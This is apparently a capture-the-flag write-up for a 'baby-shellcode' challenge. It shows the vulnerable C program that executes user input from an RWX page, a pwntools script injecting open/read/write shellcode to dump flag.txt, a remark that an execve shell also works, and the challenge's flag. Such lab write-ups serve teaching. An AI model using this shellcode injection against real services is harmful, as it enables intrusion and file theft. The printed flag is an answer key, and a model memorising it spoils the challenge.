# baby-shellcode Writeup

The whole program is four lines of logic:

```c
void *addr = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE | PROT_EXEC,
                  MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
printf(" > ");
read(0, addr, 0x1000);
((void (*)(void))addr)();
```

It hands you a page that is writable _and_ executable, copies your input into
it, and jumps to it. So you control the code that runs. There is no seccomp
filter, so there is nothing to work around.

## Solve

Send shellcode that reads the flag. The flag is `flag.txt` in the working
directory, so `open`/`read`/`write` is enough:

```python
sc = shellcraft.open("flag.txt")
sc += shellcraft.read("rax", "rsp", 0x60)
sc += shellcraft.write(1, "rsp", 0x60)
io.send(asm(sc))
```

Because the connection is a normal socket wired to the process's stdin/stdout,
`execve("/bin/sh", 0, 0)` and an interactive shell work just as well.

```sh
python3 solve.py <CHALLENGE_HOST> 22026
```

Flag: `CYBLTZ2026{c2faa03fe416fcb4f224eb9e7face7c2}`
